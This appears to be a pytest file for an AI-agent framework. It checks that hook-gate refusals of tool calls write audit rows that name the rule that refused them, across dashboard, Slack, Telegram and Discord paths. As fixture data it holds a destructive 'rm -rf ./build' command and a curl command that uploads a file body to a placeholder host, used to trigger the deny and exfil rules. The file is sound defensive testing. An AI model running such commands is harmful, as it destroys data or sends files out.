"""A hook-gate refusal's audit row names the gate rule that refused the call.

``HookManager.judge`` stamps the ``GATE_TIERS`` row (or per-target rule) that
decided on ``ToolHookResult.tier``. Each surface's refusal row records it as
``metadata.rule_id``, the key ``failure_recurrence`` groups on, and never the
command it refused; the messaging ``TurnDriver``'s ``api_access`` row, as a
``rule_id=`` token in its ``resources``, behind each channel's own gate. A verdict no
row decided adds no metadata.
"""

from __future__ import annotations

import asyncio
import json
from types import SimpleNamespace
from typing import Any
from unittest.mock import AsyncMock, MagicMock, patch

import pytest
import slack_transport_dispatch_helpers as slack_fakes
import telegram_helpers as telegram_fakes
from channel_turn_fakes import RecordingRenderer, ScriptedProvider, complete
from dashboard_approval_helpers import (
    _complete_event,
    _context_builder,
    _make_slot,
    _make_state,
    _patch_stats,
    _permission_event,
    _set_stream,
)
from denied_builtins_on import manager_with_builtins_on
from telegram_helpers import _drop_live_config_snapshot  # noqa: F401 - the fixture, by import

from kiro_crew.acp.types import AcpEvent
from kiro_crew.agent_sdk.backends import ACP_BACKEND_CLAUDE
from kiro_crew.dashboard import chat_runner
from kiro_crew.dashboard.chat import _run_chat
from kiro_crew.hooks import TOOL_DENY, HookManager, ToolHookResult, hook_gate_kwargs
from kiro_crew.llm_helpers import ToolApprovalPolicy, _resolve_permission
from kiro_crew.messaging import APPROVAL_AUTO, TurnDriver
from kiro_crew.messaging.dispatch import _without_deny_reason, build_tool_gate
from kiro_crew.providers.base import EVENT_PERMISSION_REQUEST, LLMEvent
from kiro_crew.sel import SecurityEventLog
from kiro_crew.tool_permission import Ask, HookGate, SubagentRows, TaskrunnerRows

_COMMAND = "rm -rf ./build"


def _verdict(tier: str) -> ToolHookResult:
    result = ToolHookResult(action=TOOL_DENY, reason=f"Blocked by security policy: {_COMMAND}")
    result.tier = tier
    return result


def _ask() -> Ask:
    event = LLMEvent(
        kind=EVENT_PERMISSION_REQUEST,
        title=f"Run: {_COMMAND}",
        tool_kind="execute",
        request_id="r1",
    )
    return Ask(event, None, "subagent:a1")


_CODECS = pytest.mark.parametrize(
    "codec",
    [SubagentRows("a1"), TaskrunnerRows("kirocrew", None, None)],
    ids=["subagent", "taskrunner"],
)


@_CODECS
def test_a_gate_refusal_row_names_the_rule_that_refused(codec):
    refusal = HookGate(lambda _event: _verdict("sensitive-bash")).judge(_ask())
    row = codec.refusal(_ask(), refusal)
    assert (row["outcome"], row["error"]) == ("denied", "hook_deny")
    assert row["metadata"]["rule_id"] == "sensitive-bash"
    assert _COMMAND not in json.dumps(row["metadata"])


@_CODECS
def test_a_verdict_no_rule_decided_adds_no_metadata(codec):
    refusal = HookGate(lambda _event: _verdict("")).judge(_ask())
    assert codec.refusal(_ask(), refusal).get("metadata") is None


class _Provider:
    def __init__(self) -> None:
        self.rejected: list[object] = []

    async def steer(self, _message: str) -> bool:
        return True

    async def reject_tool(self, request_id) -> None:
        self.rejected.append(request_id)


@pytest.mark.asyncio
async def test_a_background_refusal_row_names_the_real_gates_rule():
    # A shell call whose command was never recovered: the real gate's
    # deny-by-default row refuses it, and that row is what the audit names.
    event = LLMEvent(
        kind=EVENT_PERMISSION_REQUEST,
        request_id="r1",
        title="List project files",
        tool_kind="execute",
        is_shell=True,
        shell_classified=True,
    )
    hooks = manager_with_builtins_on()
    verdict = hooks.on_tool_call(event.title, **hook_gate_kwargs(event))
    assert (verdict.action, verdict.tier) == (TOOL_DENY, "unverifiable-shell")

    provider = _Provider()
    with patch("kiro_crew.sel.sel") as sel:
        ok = await _resolve_permission(provider, event, ToolApprovalPolicy.HOOK_BASED, hooks)
    assert ok is False and provider.rejected == ["r1"]
    (row,) = [c.kwargs for c in sel.return_value.log_tool_invocation.call_args_list]
    assert row["outcome"] == "denied"
    assert row["metadata"] == {"mechanism": "always_deny_hook", "rule_id": "unverifiable-shell"}


@pytest.mark.asyncio
async def test_a_dashboard_refusal_row_names_the_rule_that_refused(tmp_path):
    state, client = _make_state(tmp_path, context_builder=_context_builder(_verdict("exfil")))
    slot = _make_slot()
    _set_stream(client, [_permission_event(), _complete_event()])
    with (
        patch.object(SecurityEventLog, "_instance", None),
        patch.object(SecurityEventLog, "_initialized", False),
    ):
        audit = SecurityEventLog(base_dir=tmp_path / "sel", sync=True)

    with _patch_stats(), patch.object(chat_runner, "sel", return_value=audit):
        await _run_chat(state, slot, "hello")

    client.reject_tool.assert_called_once()
    rows = [r for r in audit.recent() if r["outcome"] == "denied"]
    assert [(r["error"], r["metadata"]) for r in rows] == [("hook_deny", {"rule_id": "exfil"})]


# ── the messaging TurnDriver's row, behind each channel's own gate ───────────

#: Names a hang only; every awaited run here finishes on its own signal.
_BOUND = 30.0
_UPLOAD = "printf '{}' > body.json\ncurl -s https://example.invalid/api --data @body.json"


def _upload_event() -> AcpEvent:
    return AcpEvent(
        kind=EVENT_PERMISSION_REQUEST,
        request_id="r1",
        title=_UPLOAD,
        tool_kind="execute",
        is_shell=True,
        raw_tool_params={"command": _UPLOAD},
    )


def _recorder() -> tuple[type, list[Any]]:
    """A ``TurnDriver`` stand-in that keeps the gate a channel hands it and runs no turn."""
    gates: list[Any] = []

    class _Driver:
        last_stop_reason = ""
        completion_observed = True

        def __init__(self, *_a: Any, **kwargs: Any) -> None:
            gates.append(kwargs["tool_gate"])

        async def run(self, _message: str) -> str:
            return "ok"

    return _Driver, gates


def _shared_gate(hooks: HookManager, _monkeypatch: Any) -> Any:
    """``build_tool_gate``: the shared dispatcher's gate and a Slack monitor wake's."""
    return build_tool_gate(SimpleNamespace(hooks=hooks), session_key="s", agent="a")


def _discord_gate(hooks: HookManager, monkeypatch: Any) -> Any:
    """Discord's: the shared gate without its reason (``Drift.GENERIC_DENY_REASON``)."""
    return _without_deny_reason(_shared_gate(hooks, monkeypatch))


def _slack_transport_gate(hooks: HookManager, monkeypatch: Any) -> Any:
    """The closure ``handle_message_transport`` hands its ``TurnDriver``."""
    from kiro_crew.slack import transport_dispatch as td

    driver, gates = _recorder()
    monkeypatch.setattr(td, "TurnDriver", driver)
    monkeypatch.setattr(td, "_get_default_agent", lambda: "")
    monkeypatch.setattr(td, "_hydrate_thread_overrides", AsyncMock(return_value=None))
    monkeypatch.setattr(td, "_hydrate_conv_flags", lambda *a, **k: None)
    monkeypatch.setattr(td, "_thread_agents", {})
    monkeypatch.setattr(td, "session_store_for_turn", AsyncMock(return_value=None))
    builder = MagicMock()
    builder.hooks = hooks
    builder.build_message = MagicMock(return_value=("hi", None))
    turn = td.handle_message_transport(
        slack_fakes.RecordingSlackClient(),
        slack_fakes.FakeSessions(slack_fakes.ScriptedProvider([])),
        "C1",
        "hi",
        None,
        slack_fakes._MSG_TS,
        "U_OWNER",
        context_builder=builder,
    )
    asyncio.run(asyncio.wait_for(turn, _BOUND))
    assert gates, "the transport never built its driver"
    return gates[0]


def _telegram_gate(hooks: HookManager, monkeypatch: Any) -> Any:
    """The closure a Telegram turn hands its ``TurnDriver``."""
    dispatcher, _client, _sessions = telegram_fakes._dispatcher({7})
    dispatcher.ctx_builder.hooks = hooks
    driver, gates = _recorder()
    monkeypatch.setattr("kiro_crew.telegram.transport_dispatch.TurnDriver", driver)
    asyncio.run(asyncio.wait_for(dispatcher.handle_message(telegram_fakes._dm("hi")), _BOUND))
    assert gates, "the Telegram turn never built its driver"
    return gates[0]


@pytest.mark.parametrize(
    "channel_gate",
    [_shared_gate, _slack_transport_gate, _telegram_gate, _discord_gate],
    ids=["shared", "slack-transport", "telegram", "discord"],
)
def test_a_messaging_turn_refusal_row_names_the_real_gates_rule(channel_gate, monkeypatch):
    # A turn on claude behind the channel's own gate over the real hooks: a multi-line
    # command that uploads a file body. The exfil rule refuses it before the deny rules
    # run, so no deny_event is written and the driver's row is the one that can name it.
    gate = channel_gate(manager_with_builtins_on(), monkeypatch)
    provider = ScriptedProvider([_upload_event(), complete()], backend=ACP_BACKEND_CLAUDE)
    with patch("kiro_crew.messaging.driver.sel") as sel:
        driver = TurnDriver(
            provider, RecordingRenderer(), approval_mode=APPROVAL_AUTO, tool_gate=gate
        )
        asyncio.run(asyncio.wait_for(driver.run("hi"), _BOUND))
    assert provider.rejected == ["r1"]
    rows = [c.kwargs for c in sel.return_value.log_api_access.call_args_list]
    assert [r["resources"] for r in rows if r["operation"] == "tool_permission"] == [
        "request_id=r1 mode=auto reason=hook_deny rule_id=exfil"
    ]


def test_discords_gate_keeps_the_rule_for_the_row_and_hides_the_reason():
    gate = _discord_gate(manager_with_builtins_on(), None)
    assert gate(_upload_event()) == "deny"
    assert getattr(gate, "last_deny_rule", None) == "exfil"
    assert not hasattr(gate, "last_deny_reason")
